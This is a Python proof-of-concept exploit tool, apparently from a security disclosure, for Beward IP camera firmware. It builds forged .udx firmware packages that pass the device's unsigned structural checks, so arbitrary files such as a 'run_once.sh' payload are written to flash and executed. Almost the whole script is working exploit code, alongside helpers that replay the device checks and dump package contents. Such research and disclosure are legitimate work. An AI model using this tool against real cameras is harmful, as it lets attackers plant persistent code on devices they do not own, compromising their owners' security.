#!/usr/bin/env python3
"""Forge a Beward .udx firmware package (B02-23, B102S 3.1.0.0.3.18) and replay the device-side
checks of ix3000!SS_NETMAIN_UpdateFile on it.

The device accepts a package after only four structural tests (see README, image 1):
    trailer[0] == trailer[0x3c] == 0x12345678        (last 64 bytes of the uploaded data)
    hdr[0x00] == hdr[0x3c] == 0x12345678
    hdr[0x0c] & 0x20                                  (model flag; the model function returns 0x20)
    hdr[0x08] & 3                                     (flag bits)
    received length == hdr[0x14]                      (strict equality, "file length not match")
There is no digest and no signature, so a package that satisfies these five lines of arithmetic
is written to flash / executed exactly like a vendor package.

Usage:
  python3 forge_udx.py build  --out poc.udx --record 'run_once.sh=payload.sh' [--record PATH=FILE ...]
                               [--set model_flag=0x20 flags=1 declared_len=<int>] [--part-index N]
  python3 forge_udx.py check  poc.udx ...            # replay the device-side checks
  python3 forge_udx.py dump   vendor.udx ...         # list header + records of any .udx
"""
import argparse
import hashlib
import pathlib
import struct
import sys

MAGIC = 0x12345678
HDR_LEN, REC_LEN, TRAILER_LEN = 64, 256, 64


def pack(records, model_flag=0x20, flags=1, version=0x10, part_index=0, declared_len=None):
    """records: list of (path, bytes). Returns the complete .udx image."""
    table_len = HDR_LEN + REC_LEN * len(records)
    body = b''.join(data for _p, data in records)
    total = table_len + len(body) + TRAILER_LEN
    hdr = struct.pack('<16I', MAGIC, version, flags, model_flag, len(records), total, part_index,
                      0, 0, 0, 0, 0, 0, 0, 0, MAGIC)
    table, offset = b'', table_len
    for path, data in records:
        name = path.encode('ascii')
        assert len(name) < 128
        table += struct.pack('<128sIII116x', name, len(data), offset, 8)   # 256-byte record: path[128] size off mode pad[116]
        offset += len(data)
    trailer = struct.pack('<II52xI', MAGIC, version, MAGIC)
    image = hdr + table + body + trailer
    assert len(image) == total
    if declared_len is not None and declared_len != total:      # negative control only
        image = image[:0x14] + struct.pack('<I', declared_len) + image[0x18:]
    return image


def parse(data):
    hdr = struct.unpack_from('<16I', data)
    recs = []
    for i in range(hdr[4]):
        name, size, off, mode = struct.unpack_from('<128sIII', data, HDR_LEN + REC_LEN * i)
        recs.append((name.split(b'\0', 1)[0].decode('ascii', 'replace'), size, off, mode))
    return hdr, recs


def device_checks(data):
    """Mirror of ix3000 0x3b014..0x3b090 (type 0x10 = .udx). Returns (accepted, [(check, ok)])."""
    hdr, _recs = parse(data)
    model = 0x20                                  # ix3000 0x6286c: mov r0,#0x20 ; bx lr
    rows = [
        ('len > 0x40', len(data) > 0x40),
        ('trailer[0x00] == 0x12345678', struct.unpack_from('<I', data, len(data) - 64)[0] == MAGIC),
        ('trailer[0x3c] == 0x12345678', struct.unpack_from('<I', data, len(data) - 4)[0] == MAGIC),
        ('hdr[0x00] == 0x12345678', hdr[0] == MAGIC),
        ('hdr[0x3c] == 0x12345678', hdr[15] == MAGIC),
        ('hdr[0x0c] & model(0x20)', bool(hdr[3] & model)),
        ('hdr[0x08] & 3', bool(hdr[2] & 3)),
        ('received length == hdr[0x14]', len(data) == hdr[5]),
    ]
    return all(ok for _n, ok in rows), rows


def cmd_build(a):
    records = []
    for spec in a.record:
        path, _sep, src = spec.partition('=')
        records.append((path, pathlib.Path(src).read_bytes()))
    fields = {kv.split('=')[0]: int(kv.split('=')[1], 0) for kv in a.set}
    image = pack(records, model_flag=fields.get('model_flag', 0x20), flags=fields.get('flags', 1),
                 declared_len=fields.get('declared_len'), part_index=a.part_index)
    pathlib.Path(a.out).write_bytes(image)
    ok, _rows = device_checks(image)
    print('built %s: %d bytes, %d record(s), sha256 %s, device checks: %s'
          % (a.out, len(image), len(records), hashlib.sha256(image).hexdigest(), 'ACCEPT' if ok else 'REJECT'))


def cmd_check(a):
    for f in a.file:
        data = pathlib.Path(f).read_bytes()
        ok, rows = device_checks(data)
        print('== %s (%d bytes, sha256 %s) -> %s' % (f, len(data), hashlib.sha256(data).hexdigest(), 'ACCEPT' if ok else 'REJECT'))
        for name, passed in rows:
            print('   [%s] %s' % ('ok' if passed else 'XX', name))


def cmd_dump(a):
    for f in a.file:
        data = pathlib.Path(f).read_bytes()
        hdr, recs = parse(data)
        print('== %s (%d bytes) hdr: magic=%#x ver=%#x flags=%#x model=%#x count=%d len=%d part=%d magic2=%#x'
              % (f, len(data), hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5], hdr[6], hdr[15]))
        for name, size, off, mode in recs:
            print('   off=%8d size=%8d mode=%#x %s' % (off, size, mode, name))


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest='cmd', required=True)
    b = sub.add_parser('build')
    b.add_argument('--out', required=True)
    b.add_argument('--record', action='append', required=True, help="'<path in device>=<host file>'")
    b.add_argument('--set', action='append', default=[], help='model_flag=.. flags=.. declared_len=.. (negative controls)')
    b.add_argument('--part-index', type=int, default=0)
    b.set_defaults(fn=cmd_build)
    for name, fn in (('check', cmd_check), ('dump', cmd_dump)):
        p = sub.add_parser(name)
        p.add_argument('file', nargs='+')
        p.set_defaults(fn=fn)
    a = ap.parse_args()
    a.fn(a)


if __name__ == '__main__':
    main()
